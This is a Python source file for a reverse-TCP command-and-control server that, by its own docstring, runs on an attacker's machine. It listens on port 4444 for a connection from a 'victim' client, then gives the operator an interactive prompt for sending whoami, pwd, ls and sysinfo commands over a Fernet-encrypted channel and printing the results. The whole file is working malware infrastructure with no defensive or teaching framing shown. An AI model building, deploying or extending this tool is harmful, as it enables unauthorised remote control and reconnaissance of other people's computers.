#!/usr/bin/env python3
"""
Reverse TCP C2 Server - Runs on Attacker machine.
Listens for incoming connections from victim clients.
"""

import argparse
import socket
import sys
import threading
import subprocess
import platform
import json
import os
from pathlib import Path

# Add parent directory to path for protocol import
sys.path.insert(0, str(Path(__file__).parent.parent))
from protocol import SecureChannel, ProtocolError


class ReverseC2Server:
    def __init__(self, host: str, port: int, key: bytes):
        self.host = host
        self.port = port
        self.channel = SecureChannel(key)
        self.running = False
        self.client_sock = None
        self.client_addr = None
    
    def start(self):
        """Start the server and listen for connections."""
        server_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        server_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        
        try:
            server_sock.bind((self.host, self.port))
            server_sock.listen(1)
            print(f"[+] Reverse C2 Server listening on {self.host}:{self.port}")
            print("[+] Waiting for victim connection...")
            
            self.running = True
            self.client_sock, self.client_addr = server_sock.accept()
            print(f"[+] Connection from {self.client_addr[0]}:{self.client_addr[1]}")
            
            self._command_loop()
            
        except KeyboardInterrupt:
            print("\n[!] Server interrupted")
        except Exception as e:
            print(f"[!] Server error: {e}")
        finally:
            self._cleanup(server_sock)
    
    def _command_loop(self):
        """Main command interaction loop."""
        print("\n[+] Available commands: whoami, pwd, ls, sysinfo, exit")
        print("[+] Type 'help' for command list\n")
        
        while self.running:
            try:
                cmd = input("c2> ").strip()
                if not cmd:
                    continue
                
                if cmd == "help":
                    self._print_help()
                    continue
                
                if cmd == "exit":
                    self._send_command(cmd)
                    print("[+] Exiting...")
                    break
                
                self._send_command(cmd)
                response = self._recv_response()
                if response is None:
                    print("[!] Connection lost")
                    break
                print(response)
                
            except KeyboardInterrupt:
                print("\n[!] Use 'exit' to quit cleanly")
            except EOFError:
                break
            except Exception as e:
                print(f"[!] Error: {e}")
                break
    
    def _send_command(self, cmd: str):
        """Send command to client."""
        try:
            self.channel.send(self.client_sock, cmd.encode())
        except Exception as e:
            print(f"[!] Send failed: {e}")
            self.running = False
    
    def _recv_response(self) -> str:
        """Receive and decode response from client."""
        try:
            data = self.channel.recv(self.client_sock)
            if data is None:
                return None
            return data.decode(errors='replace')
        except ProtocolError as e:
            print(f"[!] Protocol error: {e}")
            return None
        except Exception as e:
            print(f"[!] Receive failed: {e}")
            return None
    
    def _print_help(self):
        print("""
Available commands:
  whoami      - Get current user
  pwd         - Get current working directory
  ls [path]   - List directory contents
  sysinfo     - Get system information
  exit        - Close connection and exit
  help        - Show this help
        """)
    
    def _cleanup(self, server_sock):
        """Clean up sockets."""
        self.running = False
        if self.client_sock:
            try:
                self.client_sock.close()
            except:
                pass
        try:
            server_sock.close()
        except:
            pass
        print("[+] Server shut down")


def main():
    parser = argparse.ArgumentParser(description="Reverse TCP C2 Server")
    parser.add_argument("--host", default="0.0.0.0", help="Bind address (default: 0.0.0.0)")
    parser.add_argument("--port", type=int, default=4444, help="Listen port (default: 4444)")
    parser.add_argument("--key", required=True, help="Fernet encryption key (base64)")
    args = parser.parse_args()
    
    # Validate key
    try:
        key = args.key.encode() if isinstance(args.key, str) else args.key
        # Test key validity
        from cryptography.fernet import Fernet
        Fernet(key)
    except Exception as e:
        print(f"[!] Invalid key: {e}")
        sys.exit(1)
    
    server = ReverseC2Server(args.host, args.port, key)
    server.start()


if __name__ == "__main__":
    main()